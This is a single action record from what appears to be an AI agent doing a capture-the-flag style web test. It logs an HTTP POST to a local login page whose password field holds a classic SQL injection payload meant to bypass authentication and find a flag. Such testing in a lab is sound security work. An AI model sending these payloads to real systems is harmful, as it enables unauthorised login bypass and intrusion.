# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 补发密码字段第2个SQL注入Payload

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~2s, check response for flag or auth bypass","directly_call_tool_name":"do_http_request","directly_call_tool_params":"{\"url\": \"http://127.0.0.1:32827/index.php\", \"method\": \"POST\", \"post-params\": \"username=admin\u0026password=1'+OR+'1'%3D'1'--\", \"keyword\": \"flag\", \"redirect-times\": 3, \"show-request\": \"yes\", \"timeout\": 10}","human_readable_thought":"补发密码字段第2个SQL注入Payload","identifier":"sqli_password_payload2_retry","next_movements":[{"id":"send_password_payload2","op":"doing"}]}
```

